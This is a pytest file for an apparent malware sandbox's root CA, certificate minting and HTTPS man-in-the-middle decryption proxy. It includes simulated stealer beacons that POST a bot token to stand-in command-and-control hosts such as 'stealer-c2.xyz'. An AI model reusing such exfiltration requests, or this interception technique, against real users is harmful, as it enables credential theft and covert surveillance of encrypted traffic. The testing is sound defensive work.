"""Tests for MalVim In-Guest Root CA & Transparent HTTPS MitM Decryption Proxy."""

import asyncio
import ssl
from pathlib import Path

import pytest
from cryptography import x509

from app.hypervisor.models import OSProfile, SessionConfig
from app.hypervisor.session_manager import HypervisorSession
from app.network.ca_manager import CaManager, extract_sni_from_client_hello
from app.network.mitm_proxy import HttpsMitmProxy
from app.telemetry.models import GuestEvent, NetworkSinkEntry


class TestCaManager:
    """Test Root CA generation and dynamic leaf certificate minting."""

    def test_root_ca_generation_and_persistence(self, tmp_path: Path):
        ca_dir = tmp_path / "ca"
        ca = CaManager(ca_dir=ca_dir)

        assert (ca_dir / "ca.crt").exists()
        assert (ca_dir / "ca.key").exists()

        cert = ca.ca_cert
        assert cert.subject.get_attributes_for_oid(x509.oid.NameOID.COMMON_NAME)[0].value == "MalVim Root CA"
        bc = cert.extensions.get_extension_for_oid(x509.oid.ExtensionOID.BASIC_CONSTRAINTS).value
        assert bc.ca is True

        # Second instantiation loads existing Root CA without regenerating
        ca2 = CaManager(ca_dir=ca_dir)
        assert ca2.ca_cert.serial_number == cert.serial_number

    def test_mint_leaf_certificate_dns_and_ip(self, tmp_path: Path):
        ca = CaManager(ca_dir=tmp_path / "ca")

        # Mint DNS leaf
        ctx_dns = ca.mint_leaf_certificate("evil-c2.xyz")
        assert isinstance(ctx_dns, ssl.SSLContext)

        # Verify caching
        ctx_dns_cached = ca.mint_leaf_certificate("evil-c2.xyz")
        assert ctx_dns is ctx_dns_cached

        # Mint IP leaf
        ctx_ip = ca.mint_leaf_certificate("192.168.100.2")
        assert isinstance(ctx_ip, ssl.SSLContext)

        # Check leaf cert file on disk
        cert_file = tmp_path / "ca" / "certs" / "evil-c2.xyz.crt"
        assert cert_file.exists()
        leaf_cert = x509.load_pem_x509_certificate(cert_file.read_bytes())
        san = leaf_cert.extensions.get_extension_for_oid(x509.oid.ExtensionOID.SUBJECT_ALTERNATIVE_NAME).value
        assert x509.DNSName("evil-c2.xyz") in san

    def test_extract_sni_from_client_hello(self):
        # Synthetic TLS ClientHello record with SNI 'api.telegram.org'
        sni_bytes = b"api.telegram.org"
        ext_sni = (
            b"\x00\x00"
            + (len(sni_bytes) + 5).to_bytes(2, "big")
            + (len(sni_bytes) + 3).to_bytes(2, "big")
            + b"\x00"
            + len(sni_bytes).to_bytes(2, "big")
            + sni_bytes
        )
        exts = len(ext_sni).to_bytes(2, "big") + ext_sni
        ch = (
            b"\x01\x00\x00"
            + (34 + 1 + 2 + 1 + len(exts)).to_bytes(1, "big")
            + b"\x03\x03"
            + (b"\xaa" * 32)
            + b"\x00"
            + b"\x00\x02\x00\x2f"
            + b"\x01\x00"
            + exts
        )
        rec = b"\x16\x03\x01" + len(ch).to_bytes(2, "big") + ch

        extracted = extract_sni_from_client_hello(rec)
        assert extracted == "api.telegram.org"

        # Non-TLS or truncated data returns None gracefully
        assert extract_sni_from_client_hello(b"GET / HTTP/1.1\r\n") is None
        assert extract_sni_from_client_hello(b"") is None


class TestHttpsMitmProxy:
    """Test transparent in-flight TLS termination and HTTP cleartext decryption."""

    @pytest.mark.asyncio
    async def test_tls_handshake_and_decryption(self, tmp_path: Path):
        ca = CaManager(ca_dir=tmp_path / "ca")
        ca_cert_path = tmp_path / "ca" / "ca.crt"

        events: list[GuestEvent] = []
        sinks: list[NetworkSinkEntry] = []

        def on_event(ev: GuestEvent, s: NetworkSinkEntry) -> None:
            events.append(ev)
            sinks.append(s)

        proxy = HttpsMitmProxy(
            host="127.0.0.1",
            port=0,
            session_id="test-mitm-session",
            ca_manager=ca,
            on_event=on_event,
        )
        await proxy.start()

        try:
            # Client connects using TLS, trusting the Root CA
            client_ctx = ssl.create_default_context(cafile=str(ca_cert_path))
            reader, writer = await asyncio.open_connection(
                "127.0.0.1",
                proxy.port,
                ssl=client_ctx,
                server_hostname="stealer-c2.xyz",
            )

            req_body = '{"hwid":"MALVIM-001","token":"bot987654321:AAEk9xyz"}'
            http_req = (
                f"POST /api/v1/gate.php HTTP/1.1\r\n"
                f"Host: stealer-c2.xyz\r\n"
                f"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n"
                f"Content-Type: application/json\r\n"
                f"Content-Length: {len(req_body)}\r\n\r\n"
                f"{req_body}"
            ).encode("utf-8")

            writer.write(http_req)
            await writer.drain()

            resp = await reader.read(500)
            resp_str = resp.decode("iso-8859-1")
            assert "200 OK" in resp_str
            assert "malvim_https_decrypted" in resp_str

            writer.close()
            await writer.wait_closed()

            # Verify decrypted sink entry
            assert len(sinks) == 1
            sink = sinks[0]
            assert sink.type == "https"
            assert sink.tls_decrypted is True
            assert sink.sni == "stealer-c2.xyz"
            assert sink.method == "POST"
            assert sink.path == "/api/v1/gate.php"
            assert sink.request_body == req_body
            assert "token" in sink.request_body
            assert "malvim_https_decrypted" in (sink.response_body or "")

            # Verify guest event
            assert len(events) == 1
            ev = events[0]
            assert ev.category == "network"
            assert ev.action == "https_decrypted"
            assert "tls_decrypted" in ev.tags
            assert ev.target is not None
            assert ev.target.domain == "stealer-c2.xyz"

        finally:
            await proxy.stop()

    @pytest.mark.asyncio
    async def test_suricata_ids_rule_trigger_on_decrypted_payload(self, tmp_path: Path):
        ca = CaManager(ca_dir=tmp_path / "ca")
        ca_cert_path = tmp_path / "ca" / "ca.crt"

        sinks: list[NetworkSinkEntry] = []
        proxy = HttpsMitmProxy(
            host="127.0.0.1",
            port=0,
            session_id="test-ids-session",
            ca_manager=ca,
            on_event=lambda ev, s: sinks.append(s),
        )
        await proxy.start()

        try:
            client_ctx = ssl.create_default_context(cafile=str(ca_cert_path))
            reader, writer = await asyncio.open_connection(
                "127.0.0.1",
                proxy.port,
                ssl=client_ctx,
                server_hostname="trojan-gate.net",
            )

            # Trigger ET MALWARE C2 Gate rule (gate.php)
            http_req = (
                b"POST /gate.php HTTP/1.1\r\n"
                b"Host: trojan-gate.net\r\n"
                b"User-Agent: curl/7.88.1\r\n"
                b"Content-Length: 0\r\n\r\n"
            )
            writer.write(http_req)
            await writer.drain()

            await reader.read(200)
            writer.close()
            await writer.wait_closed()

            assert len(sinks) == 1
            assert sinks[0].tls_decrypted is True
            assert len(sinks[0].ids_alerts) > 0
            alert_names = [a.get("name") for a in sinks[0].ids_alerts]
            assert any("Gate" in name or "POST" in name for name in alert_names)

        finally:
            await proxy.stop()


class TestHypervisorForwarderHookup:
    """Verify QEMU port 443 SLIRP forwarding rules and session manager allocation."""

    def test_session_manager_guestfwd_includes_443(self):
        config = SessionConfig(
            session_id="test-fwd-session",
            os_profile=OSProfile.LINUX_ALPINE,
            enable_network=True,
        )
        session = HypervisorSession(config, 12, 6092)

        assert session.https_mitm_port >= 19000
        cmd = session.build_qemu_args()
        cmd_str = " ".join(cmd)

        assert (
            f"guestfwd=tcp:192.168.100.2:443-tcp:127.0.0.1:{session.https_mitm_port}" in cmd_str
            or f"127.0.0.1:{session.https_mitm_port}" in cmd_str
            and "guestfwd=tcp:192.168.100.2:443-" in cmd_str
        )
        assert (
            f"guestfwd=tcp:192.168.100.2:80-tcp:127.0.0.1:{session.http_sink_port}" in cmd_str
            or (
                f"127.0.0.1:{session.http_sink_port}" in cmd_str
                and "guestfwd=tcp:192.168.100.2:80-" in cmd_str
            )
        )
